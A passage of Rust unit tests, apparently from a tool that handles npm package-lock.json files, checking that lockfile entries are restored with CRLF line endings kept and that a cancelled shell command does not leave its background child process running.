        let path = dir.path().join("package-lock.json");
        let as_npm = |v: &Value| serde_json::to_string_pretty(v).unwrap().replace('\n', "\r\n") + "\r\n";
        std::fs::write(&path, as_npm(&after)).unwrap();
        restore_untouched(&path, &as_npm(&before)).unwrap();
        let written = std::fs::read_to_string(&path).unwrap();
        let mut expected = after.clone();
        expected["packages"]["node_modules/native"] = before["packages"]["node_modules/native"].clone();
        expected["packages"]["node_modules/moved"] = before["packages"]["node_modules/x/node_modules/moved"].clone();
        expected["packages"]["node_modules/tool"] = json!(entry("4.0.0", json!({"libc": ["musl"]})));
        assert_eq!(serde_json::from_str::<Value>(&written).unwrap(), expected);
        assert!(written.ends_with("}\r\n") && written.matches('\n').count() == written.matches("\r\n").count());
        // Nothing to restore: the file is left as npm wrote it.
        std::fs::write(&path, "{\"packages\":{}}").unwrap();
        restore_untouched(&path, &as_npm(&before)).unwrap();
        assert_eq!(std::fs::read_to_string(&path).unwrap(), "{\"packages\":{}}");
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn a_command_cut_off_takes_what_it_started_with_it() {
        let dir = tempfile::tempdir().unwrap();
        let run = sh(dir.path(), "sh", &["-c", "sleep 30 & echo $! > child; wait"]);
        assert!(tokio::time::timeout(Duration::from_secs(2), run).await.is_err());
        let child: i32 = std::fs::read_to_string(dir.path().join("child")).unwrap().trim().parse().unwrap();
        // SAFETY: signal 0 only asks whether the process is there.
        let alive = || unsafe { libc::kill(child, 0) } == 0;
        for _ in 0..50 {
            if !alive() {
                return;
            }
            tokio::time::sleep(Duration::from_millis(100)).await;
        }
        panic!("the command's own child outlived it");
    }
}
